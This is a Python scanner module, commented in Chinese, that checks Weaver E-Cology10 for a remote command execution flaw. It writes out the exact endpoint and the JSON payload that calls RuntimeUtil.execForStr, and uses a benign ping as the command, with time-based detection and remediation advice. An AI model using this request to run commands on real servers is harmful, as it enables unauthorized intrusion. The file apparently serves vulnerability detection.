"""泛微 E-Cology10 远程命令执行漏洞 POC

漏洞说明:
    泛微 E-Cology10 的 /papi/esearch/data/devops/dubboApi/debug/method 接口
    存在远程命令执行漏洞，攻击者可通过构造特定 JSON 数据调用 RuntimeUtil.execForStr 执行任意命令。

参考:
    - eeeeeeeeee-code/POC: wpoc/泛微OA/泛微 E-Cology10远程命令执行漏洞.md
"""

import asyncio
from modules.poc.base import BasePOC
from utils.logger import ScanResult


class WeaverEcology10RCEPOC(BasePOC):
    tags = ["oa", "rce", "weaver"]
    name = "泛微 E-Cology10 远程命令执行"
    severity = "critical"
    category = "远程代码执行"
    poc_id = "WeaverEcology10RCE"

    # 无害验证命令：ping 127.0.0.1 在 Windows 和 Linux 都可用
    VERIFY_CMD = "ping 127.0.0.1 -n 3"
    VERIFY_TIMEOUT = 8  # 时间延迟验证超时（秒）

    async def check(self):
        url = self._build_url("/papi/esearch/data/devops/dubboApi/debug/method")
        url += "?interfaceName=cn.hutool.core.util.RuntimeUtil&methodName=execForStr"

        payload = [[self.VERIFY_CMD]]

        try:
            start = asyncio.get_event_loop().time()
            resp = await self.http.post(url, json=payload, timeout=self.VERIFY_TIMEOUT)
            elapsed = asyncio.get_event_loop().time() - start
        except Exception:
            return None

        if not resp or resp.get("status") != 200:
            return None

        text = resp.get("text", "")

        # 验证逻辑：响应耗时明显增长（>2秒）说明命令被执行
        # 同时响应体不应是标准的错误页面
        if elapsed > 2.0 and len(text) < 5000:
            # 排除常见的错误页面特征
            error_indicators = ["error page", "404 not found", "500 internal server error", "<html", "<script"]
            if not any(ind in text.lower() for ind in error_indicators):
                self.logger.add_result(ScanResult(
                    module="漏洞扫描",
                    name=self.name,
                    severity=self.severity,
                    target=url,
                    detail="泛微 E-Cology10 dubboApi/debug/method 接口存在远程命令执行漏洞，"
                           "通过 RuntimeUtil.execForStr 可执行任意系统命令。",
                    evidence=f"请求耗时 {elapsed:.1f}s（基线通常 <0.5s），响应长度 {len(text)} 字节",
                    solution="升级泛微 E-Cology10 至官方修复版本；限制 /papi/esearch/data/devops/dubboApi/debug/method 接口访问。",
                    references=["https://github.com/eeeeeeeeee-code/POC"],
                ))
                return True

        return None